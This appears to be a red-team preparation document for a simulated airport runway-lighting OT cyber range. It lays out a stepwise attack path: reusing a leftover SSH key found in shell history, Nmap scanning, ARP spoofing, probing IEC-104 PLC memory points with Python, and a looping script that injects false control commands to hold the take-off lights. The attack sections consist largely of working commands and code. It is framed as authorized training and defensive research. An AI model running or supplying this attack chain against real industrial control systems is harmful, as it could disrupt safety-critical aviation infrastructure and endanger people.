# Aviation Runway Simulation System Exploit and Attack Path Introduction [Preparation]

This document is the preparation file describes one possible red-team attack-path scenario against the Aviation Runway Light Simulation OT environment (Cyber Range) for authorized testing, training, and defensive research. It will show step by step about how to exploit the system then implement the False Command Injection Attack focus on the ABB AC500 PLC simulator's changeable memory IOA points.  

> **Note** : This document only include the attack path and scenario on the OT environment. Do **not** use these procedures on production systems without explicit written permission from system owners and appropriate legal approvals.

[TOC]

------

### Attack Scenario Introduction

This preparation document summarizes a multi-staged attack path against an airport OT network with the objective of injecting false IEC-104 control commands to a runway lighting PLC (false command injection — FCI). The scenario centers on several ABB AC500 PLC simulators in the system whose changeable memory IOA points are used to control the lights and indicator on the airport runway. The network configuration and attack path is show in below diagram:

![](1_CaseStudy_FCI_Img/s_02.png)

The attack follow contents six main steps to move from an IT network into the OT environment, discover IEC-104 devices, identify PLC's changeable IOA memory points, and inject false commands to a runway light controller:

- Compromise a misconfigured Tower OCC workstation in the ATC operation room.
- Network discovery (Nmap) of the Tower/OCC operation room subnet.
- ARP spoofing to mirror/eavesdrop the HMI ↔ PLC traffic.
- Analyze IEC-104 traffic to detect PLCs and memory mapping.
- Probe to find changeable IOA (CP) points on the target PLC.
- Deliver a persistent false command injection to the PLC.



------

### Step 1 — Compromise the Misconfigured Tower OCC Workstation

In the attack scenario configuration, a temporary workstation in the tower operation room was left accessible via an SSH routing rule that should have been removed after system testing work. The misconfigured routing rule permits remote login from an IT-side host into the workstation on the Level-2 OT network. A red-team operator can leverage this misconfiguration to jump from the IT network into OT.

From the IT-side host, the attacker locates the test engineer’s artifacts (e.g., shell history or private keys) to reach the workstation. Example artifacts observed on the adversary host:

```
cat ~/.bash_histor
```

Use captured command in logs to find the ssh target and key file:

```
ssh -i /user/testEnginer/testKey.pem testEnginer@10.107.121.5
```

**Finding:** misconfigured routing + leftover credentials of the security careless test engineer.



------

### Step 2 — Network Discovery (Nmap exploitation)

From the compromised workstation the attacker performs subnet discovery to enumerate OT hosts. Example scan:

```
nmap 10.107.121.0/24 
```

**Finding**: two IP address `10.107.121.1` and `10.107.121.7`

Then he uses the Nmap to scan the ports and possible OS version of the 2 target IP addresses to identify HMI hosts (Windows) and network switches with commands:

```
nmap -sV 10.107.121.7
nmap -sV 10.107.121.1
```

**Result:** two candidate IPs identified `10.107.121.1` and `10.107.121.7`; HMI is identified and selected for traffic analysis.



------

### Step 3 — ARP spoofing and traffic capture

With the HMI and switch IPs identified, the attacker uses an ARP-poisoning tool (e.g., Ettercap https://www.ettercap-project.org/) to redirect traffic through the compromised workstation and capture packets for off-line analysis.

**Original traffic flow**

```mermaid
flowchart LR
    A[Tower_OCC_HMI] --> |IEC60870-5-104|B
    B[Switch_OP] --> |IEC60870-5-104|A

```

**Traffic flow during ARP-poisoning**

```mermaid
flowchart LR
    A[Tower_OCC_HMI] --> |IEC60870-5-104|B
    B[Victim_Workstation] --> |IEC60870-5-104|D
    B[Victim_Workstation] -->|pcap|C
    C[Traffic_Mirroing]
    D[Switch_OP] --> |IEC60870-5-104|A
```

**Key findings from mirrored traffic:**

- The OT protocol in use is **IEC 60870-5-104 (IEC-104)**.
- Multiple remote PLC nodes report to the HMI (5 nodes observed from a different subnet).



------

### Step 4 — IEC-104 Packet Analysis & PLC Detection

The packet analysis reveals reporting patterns and station addresses consistent with multiple PLCs. The attacker builds a memory mapping inventory for the five PLCs discovered.

**Example PLC metadata (summary):**

- **PLC01** — `air-ed-plc01-air` — IP `10.107.108.5` — Station index `11`
- **PLC02** — `air-ed-plc02-air` — IP `10.107.108.6` — Station index `12`
- **PLC03** — `air-ed-plc03-air` — IP `10.107.108.7` — Station index `13`
- **PLC04** — `air-ed-plc04-air` — IP `10.107.108.8` — Station index `14`
- **PLC05** — `air-ed-plc05-air` — IP `10.107.108.9` — Station index `15`

Then the attacker build five memory mapping  tables as shown below:

#### PLC01 : air-ed-plc01-air

- **PLC IP Address**: 10.107.108.5
- **PLC type** : IEC104-PLC
- **PLC Station Index**: 11

- **Airport CI State Sensor Memory Config:**

| Memory Point IOA | IEC104 IOA Point Type | Memory Point Val Type |
| ---------------- | --------------------- | --------------------- |
| `0x000001`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000002`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000003`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000004`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000005`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000006`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000007`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
|                  |                       |                       |

#### PLC02: air-ed-plc02-air

- **PLC IP Address**: 10.107.108.6
- **PLC type** : IEC104-PLC
- **PLC Station Index**: 12
- **Airport Runway Light Power Sensor Memory Config**:

| Memory Point IOA | IEC104 IOA Point Type | Memory Point Type     |
| ---------------- | --------------------- | --------------------- |
| `0x000001`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000002`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000003`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000004`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000005`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000006`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000007`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000008`       | Measurement Point     | `c104.Type.M_SP_NA_1` |

#### PLC03 : air-ed-plc03-air

- **PLC IP Address**: 10.107.108.7
- **PLC type** : IEC104-PLC
- **PLC Station Index**: 13
- **Airport Runway Light Power Sensor Memory Config**

| Memory Point IOA | IEC104 IOA Point Type | Memory Point Type     |
| ---------------- | --------------------- | --------------------- |
| `0x000001`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000002`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000003`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000004`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000005`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000006`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000007`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000008`       | Measurement Point     | `c104.Type.M_SP_NA_1` |

#### PLC04 : air-ed-plc04-air

- **PLC IP Address**: 10.107.108.8
- **PLC type** : IEC104-PLC
- **PLC Station Index**: 14
- **Airport Runway Light State Sensor Memory Config**

| Memory Point IOA | IEC104 IOA Point Type | Memory Point Type     |
| ---------------- | --------------------- | --------------------- |
| `0x000001`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000002`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000003`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000004`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000005`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000006`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000007`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000008`       | Measurement Point     | `c104.Type.M_SP_NA_1` |

#### PCL05 : air-ed-plc05-air

- **PLC IP Address**: 10.107.108.9
- **PLC type** : IEC104-PLC
- **PLC Station Index**: 15
- **Airport Runway Light State Sensor Memory Config**

| Memory Point IOA | IEC104 IOA Point Type | Memory Point Type     |
| ---------------- | --------------------- | --------------------- |
| `0x000001`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000002`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000003`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000004`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000005`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000006`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000007`       | Measurement Point     | `c104.Type.M_SP_NA_1` |
| `0x000008`       | Measurement Point     | `c104.Type.M_SP_NA_1` |



------

### Step 5 — Identify Changeable IOA Memory Points (CP)

Traffic monitoring shows that PLC01 and PLC02 have frequently changing values and they are likely controlling the runway currently in use. The attacker needs to identify which IEC-104 IOA points are *changeable* (such as controllable via CP/C_RC types) rather than read-only measurement points.

The attacker installed the python c104 lib:  https://iec104-python.readthedocs.io/latest/ to build the memory points probing program then try every memory from 9 to 16777215 with every kind of IEC104 port type list in this link: https://infosys.beckhoff.com/english.php?content=../content/1033/tf6500_tc3_iec60870_5_10x/984447883.html&id=. Or use the IEC 104 communication lib in this link: https://github.com/LiuYuancheng/PLC_and_RTU_Simulator/blob/main/IEC_104_PLC_Simulator/src/iec104Comm.py

This is sample scan code: 

```python
STATION_ADDR = 11
client = iec104Comm.iec104Client('10.107.108.6', port=2404)
client.addStation(STATION_ADDR)
for ioa in range(9, 3000):
	client.addPoint(STATION_ADDR, ioa, pointType=C_STEP_TYPE)
client.startConnection()
ioa_list = []
for ioa in range(9, 3000)
	result = client.getServerPointValue(STATION_ADDR, ioa)
	if result is not None:
		ioa_list.append(ioa)
```

The attacker uses an IEC-104 client library to probe IOA addresses and record any server responses that indicate writable control points ( all the not "None" read response IOA point address) to build a attack points table as shown below:

**Airport Runway Light Power Controller Memory Config**

| Memory Point IOA | IEC104 IOA Point Type | Memory Point Type     | Init Val              |
| ---------------- | --------------------- | --------------------- | --------------------- |
| `0x000011`       | Changeable Point      | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000012`       | Changeable Point      | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000013`       | Changeable Point      | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000014`       | Changeable Point      | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000015`       | Changeable Point      | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000016`       | Changeable Point      | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000017`       | Changeable Point      | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000018`       | Changeable Point      | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |



------

### Step 6 — Implement False Command Injection Attack

Once the changeable IOA points are identified, the attacker can script repeated writes to that address to force control changes. Below is an example to inject false light power turn on command to the PLC01 memory address `0x000013`: 

```python
import os
import sys
import time
import random 
import c104

print("Current working directory is : %s" % os.getcwd())
DIR_PATH = dirpath = os.path.dirname(os.path.abspath(__file__))
print("Current source code location : [%s]" % dirpath)

print("Test import lib: ")
try:
    import iec104Comm
    from iec104Comm import M_BOOL_TYPE, M_FLOAT_TYPE, C_STEP_TYPE
except ImportError as err:
    print("Import error: %s" % str(err))
    exit()
print("- pass")

#-----------------------------------------------------------------------------
#-----------------------------------------------------------------------------
# same station and point configuration as the server side.
STATION_ADDR = 11
OVERRD_MEMORY_IOA = 13

client = iec104Comm.iec104Client('127.0.0.1', port=2404)

client.addStation(STATION_ADDR)
client.addPoint(STATION_ADDR, OVERRD_MEMORY_IOA, pointType=C_STEP_TYPE)
client.startConnection()
print("Start the runway take off light signal FCI attack...")
time.sleep(4)

while True:
    print("False command value IEC104 Step HIGHER to PLC %s data block address %s" %(STATION_ADDR, OVERRD_MEMORY_IOA))
    client.setServerPointStepValue(STATION_ADDR, OVERRD_MEMORY_IOA, c104.Step.HIGHER)
    time.sleep(1)

client.stopConnection()
```

When he executed the program, the attack scrip will keep overwriting the PLC's control setting via inject the false value `c104.Step.HIGHER` to the take off holding control PLC to block the plane take off process.



------

### Step 7 —  Cascading Operational Impact

After successful false command injection against the runway light PLC can produce operational cascades:

- An inbound aircraft (**Plane-02**) reaches final approach pattern while the departure aircraft (**Plane-01**) remains at the departure hold point because the physical take-off light was never turned off. The plane02 pilot detect the runway occupied scenario from the radar and vision.
- The inbound pilot executes an emergency missed approach / go-around  (aborts landing and climbs back to the published holding pattern) to avoid possible collision.
- Plane-02 re-enters the holding pattern and may be vectored or sequenced behind other traffic; fuel burn increases as the flight remains airborne longer than planned.

After extended loitering, the inbound pilot declares a **fuel-low** condition to ATC. This immediately upgrades the flight’s priority and triggers emergency handling/landing sequencing. The simulator displays the fuel-low alarm and the resulting operational escalation. (As shown in the physical world simulator below) 

![](1_CaseStudy_FCI_Img/s_20.png)



------

> last edit by 11/10/2025 